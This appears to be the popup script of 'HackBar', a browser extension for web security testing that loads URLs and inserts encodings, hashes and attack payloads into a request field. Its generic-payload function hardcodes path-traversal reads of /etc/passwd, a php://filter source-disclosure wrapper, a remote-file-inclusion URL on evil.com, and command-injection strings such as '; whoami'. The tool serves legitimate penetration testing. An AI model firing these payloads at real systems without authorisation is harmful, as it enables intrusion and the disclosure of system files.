// popup/popup.js - Lógica del popup de HackBar

document.addEventListener('DOMContentLoaded', initializePopup);

// ============================================
// INITIALIZATION
// ============================================
async function initializePopup() {
    try {
        setupTabs();
        setupEventListeners();
        await loadCurrentURL();
        console.log('[HackBar] Popup initialized successfully');
    } catch (error) {
        console.error('[HackBar] Initialization error:', error);
        showNotification('Failed to initialize HackBar', 'error');
    }
}

// ============================================
// TAB SYSTEM
// ============================================
function setupTabs() {
    const tabButtons = document.querySelectorAll('.tab-btn');
    const tabPanes = document.querySelectorAll('.tab-pane');
    
    tabButtons.forEach(button => {
        button.addEventListener('click', () => {
            const targetTab = button.dataset.tab;
            
            // Remove active class from all buttons and panes
            tabButtons.forEach(btn => btn.classList.remove('active'));
            tabPanes.forEach(pane => pane.classList.remove('active'));
            
            // Add active class to clicked button and corresponding pane
            button.classList.add('active');
            document.getElementById(`tab-${targetTab}`).classList.add('active');
        });
    });
}

// ============================================
// EVENT LISTENERS
// ============================================
function setupEventListeners() {
    // URL operations
    document.getElementById('btn-load-url').addEventListener('click', loadCurrentURL);
    document.getElementById('btn-split-url').addEventListener('click', splitURL);
    document.getElementById('btn-execute').addEventListener('click', executeURL);
    
    // Payload buttons
    const payloadButtons = document.querySelectorAll('.btn-payload');
    payloadButtons.forEach(button => {
        button.addEventListener('click', handlePayloadClick);
    });
    
    // Utilities
    document.getElementById('btn-copy').addEventListener('click', copyToClipboard);
    document.getElementById('btn-clear').addEventListener('click', clearAll);
    
    // Auto-save state
    document.getElementById('url-input').addEventListener('input', debounce(saveState, 500));
    document.getElementById('post-data').addEventListener('input', debounce(saveState, 500));
    document.getElementById('referer-data').addEventListener('input', debounce(saveState, 500));
}

// ============================================
// URL OPERATIONS
// ============================================
async function loadCurrentURL() {
    try {
        const response = await browser.runtime.sendMessage({ action: 'getCurrentUrl' });
        if (response) {
            document.getElementById('url-input').value = response;
            showNotification('URL loaded', 'success');
        }
    } catch (error) {
        console.error('[HackBar] Error loading URL:', error);
        showNotification('Failed to load URL', 'error');
    }
}

async function splitURL() {
    try {
        const url = document.getElementById('url-input').value.trim();
        if (!url) {
            showNotification('Please enter a URL first', 'warning');
            return;
        }
        
        const response = await browser.runtime.sendMessage({
            action: 'splitUrl',
            url: url
        });
        
        if (response) {
            document.getElementById('url-input').value = response;
            showNotification('URL split successfully', 'success');
        }
    } catch (error) {
        console.error('[HackBar] Error splitting URL:', error);
        showNotification('Failed to split URL', 'error');
    }
}

async function executeURL() {
    try {
        const url = document.getElementById('url-input').value.trim();
        const postData = document.getElementById('post-data').value.trim();
        const referer = document.getElementById('referer-data').value.trim();
        
        if (!url) {
            showNotification('Please enter a URL', 'warning');
            return;
        }
        
        showNotification('Executing request...', 'info');
        
        const response = await browser.runtime.sendMessage({
            action: 'loadUrl',
            url: url,
            postData: postData,
            referrer: referer
        });
        
        if (response && response.success) {
            showNotification('Request executed successfully', 'success');
        } else {
            showNotification('Failed to execute request', 'error');
        }
    } catch (error) {
        console.error('[HackBar] Error executing URL:', error);
        showNotification('Failed to execute request', 'error');
    }
}

// ============================================
// PAYLOAD HANDLING
// ============================================
async function handlePayloadClick(event) {
    const button = event.currentTarget;
    const action = button.dataset.action;
    const method = button.dataset.method;
    const payload = button.dataset.payload;
    const type = button.dataset.type;
    
    try {
        switch (action) {
            case 'encode':
                await handleEncode(method);
                break;
            
            case 'hash':
                await handleHash(method);
                break;
            
            case 'sql':
                await handleSQL(payload);
                break;
            
            case 'xss':
                await handleXSS(payload);
                break;
            
            case 'payload':
                await handleGenericPayload(type);
                break;
            
            default:
                showNotification('Unknown action', 'error');
        }
    } catch (error) {
        console.error('[HackBar] Payload error:', error);
        showNotification('Failed to generate payload', 'error');
    }
}

// ============================================
// ENCODING/HASHING
// ============================================
async function handleEncode(method) {
    const textarea = document.getElementById('url-input');
    const text = getSelectedText(textarea) || textarea.value;
    
    if (!text) {
        showNotification('Please enter or select some text', 'warning');
        return;
    }
    
    try {
        const response = await browser.runtime.sendMessage({
            action: 'encodeText',
            text: text,
            method: method
        });
        
        if (response && !response.startsWith('Error:')) {
            updateTextArea(textarea, response);
            showNotification(`${method} applied successfully`, 'success');
        } else {
            showNotification(response || 'Encoding failed', 'error');
        }
    } catch (error) {
        console.error('[HackBar] Encoding error:', error);
        showNotification('Encoding failed', 'error');
    }
}

async function handleHash(algorithm) {
    const textarea = document.getElementById('url-input');
    const text = getSelectedText(textarea) || textarea.value;
    
    if (!text) {
        showNotification('Please enter or select some text', 'warning');
        return;
    }
    
    try {
        const response = await browser.runtime.sendMessage({
            action: 'hashText',
            text: text,
            algorithm: algorithm
        });
        
        if (response && !response.startsWith('Error:')) {
            updateTextArea(textarea, response);
            showNotification(`${algorithm.toUpperCase()} hash generated`, 'success');
        } else {
            showNotification(response || 'Hashing failed', 'error');
        }
    } catch (error) {
        console.error('[HackBar] Hashing error:', error);
        showNotification('Hashing failed', 'error');
    }
}

// ============================================
// SQL PAYLOAD GENERATION
// ============================================
async function handleSQL(payloadPath) {
    try {
        // Si el payload requiere parámetros, podríamos mostrar un diálogo
        let params = {};
        
        // Casos especiales que necesitan input
        if (payloadPath.includes('union')) {
            params.columns = 10; // Default, podría ser configurable
        } else if (payloadPath.includes('tables')) {
            // Podría pedir el nombre de la base de datos
            params.dbName = 'DATABASE()';
        } else if (payloadPath.includes('columns')) {
            // Podría pedir el nombre de la tabla
            params.tableName = '';
        }
        
        const response = await browser.runtime.sendMessage({
            action: 'generateSQL',
            type: payloadPath,
            params: params
        });
        
        if (response && !response.startsWith('Error:')) {
            const textarea = document.getElementById('url-input');
            updateTextArea(textarea, response);
            showNotification('SQL payload generated', 'success');
        } else {
            showNotification(response || 'Failed to generate SQL payload', 'error');
        }
    } catch (error) {
        console.error('[HackBar] SQL generation error:', error);
        showNotification('Failed to generate SQL payload', 'error');
    }
}

// ============================================
// XSS PAYLOAD GENERATION
// ============================================
async function handleXSS(payloadPath) {
    try {
        const response = await browser.runtime.sendMessage({
            action: 'generateXSS',
            type: payloadPath,
            params: {}
        });
        
        if (response && !response.startsWith('Error:')) {
            const textarea = document.getElementById('url-input');
            updateTextArea(textarea, response);
            showNotification('XSS payload generated', 'success');
        } else {
            showNotification(response || 'Failed to generate XSS payload', 'error');
        }
    } catch (error) {
        console.error('[HackBar] XSS generation error:', error);
        showNotification('Failed to generate XSS payload', 'error');
    }
}

// ============================================
// GENERIC PAYLOAD HANDLING
// ============================================
async function handleGenericPayload(type) {
    try {
        // Extraer categoría y tipo específico
        const [category, specific] = type.split('.');
        
        let payload = '';
        
        // Implementar generación de payloads genéricos
        if (category === 'lfi') {
            switch (specific) {
                case 'basic':
                    payload = '../../../../etc/passwd';
                    break;
                case 'nullByte':
                    payload = '../../../../etc/passwd%00';
                    break;
                case 'wrapper':
                    payload = 'php://filter/convert.base64-encode/resource=index.php';
                    break;
            }
        } else if (category === 'rfi') {
            switch (specific) {
                case 'basic':
                    payload = 'http://evil.com/shell.txt';
                    break;
            }
        } else if (category === 'cmd') {
            switch (specific) {
                case 'semicolon':
                    payload = '; whoami';
                    break;
                case 'pipe':
                    payload = '| whoami';
                    break;
                case 'and':
                    payload = '&& whoami';
                    break;
                case 'or':
                    payload = '|| whoami';
                    break;
            }
        }
        
        if (payload) {
            const textarea = document.getElementById('url-input');
            updateTextArea(textarea, payload);
            showNotification('Payload generated', 'success');
        } else {
            showNotification('Payload not found', 'error');
        }
    } catch (error) {
        console.error('[HackBar] Generic payload error:', error);
        showNotification('Failed to generate payload', 'error');
    }
}

// ============================================
// UTILITY FUNCTIONS
// ============================================
function getSelectedText(textarea) {
    const start = textarea.selectionStart;
    const end = textarea.selectionEnd;
    
    if (end - start > 0) {
        return textarea.value.substring(start, end);
    }
    return null;
}

function updateTextArea(textarea, text) {
    const selectedText = getSelectedText(textarea);
    
    if (selectedText) {
        // Replace selected text
        const start = textarea.selectionStart;
        const end = textarea.selectionEnd;
        textarea.value = textarea.value.substring(0, start) + text + textarea.value.substring(end);
        // Restore selection
        textarea.setSelectionRange(start, start + text.length);
    } else {
        // Replace all content
        textarea.value = text;
    }
    
    textarea.focus();
}

async function copyToClipboard() {
    try {
        const text = document.getElementById('url-input').value;
        await navigator.clipboard.writeText(text);
        showNotification('Copied to clipboard', 'success');
    } catch (error) {
        console.error('[HackBar] Copy error:', error);
        showNotification('Failed to copy', 'error');
    }
}

function clearAll() {
    document.getElementById('url-input').value = '';
    document.getElementById('post-data').value = '';
    document.getElementById('referer-data').value = '';
    showNotification('All fields cleared', 'info');
}

// ============================================
// STATE MANAGEMENT
// ============================================
async function saveState() {
    try {
        await browser.runtime.sendMessage({
            action: 'updateState',
            updates: {
                currentUrl: document.getElementById('url-input').value,
                postData: document.getElementById('post-data').value,
                referrer: document.getElementById('referer-data').value
            }
        });
    } catch (error) {
        console.error('[HackBar] State save error:', error);
    }
}

// ============================================
// NOTIFICATIONS
// ============================================
function showNotification(message, type = 'info') {
    // Remove existing notifications
    const existing = document.querySelectorAll('.notification');
    existing.forEach(n => n.remove());
    
    // Create notification
    const notification = document.createElement('div');
    notification.className = `notification ${type}`;
    notification.textContent = message;
    
    // Add to document
    document.body.appendChild(notification);
    
    // Remove after 3 seconds
    setTimeout(() => {
        if (notification.parentNode) {
            notification.style.animation = 'slideOut 0.3s ease-out forwards';
            setTimeout(() => notification.remove(), 300);
        }
    }, 3000);
}

// ============================================
// HELPER FUNCTIONS
// ============================================
function debounce(func, wait) {
    let timeout;
    return function executedFunction(...args) {
        const later = () => {
            clearTimeout(timeout);
            func(...args);
        };
        clearTimeout(timeout);
        timeout = setTimeout(later, wait);
    };
}

// Add slide out animation
const style = document.createElement('style');
style.textContent = `
    @keyframes slideOut {
        to {
            transform: translateX(100%);
            opacity: 0;
        }
    }
`;
document.head.appendChild(style);
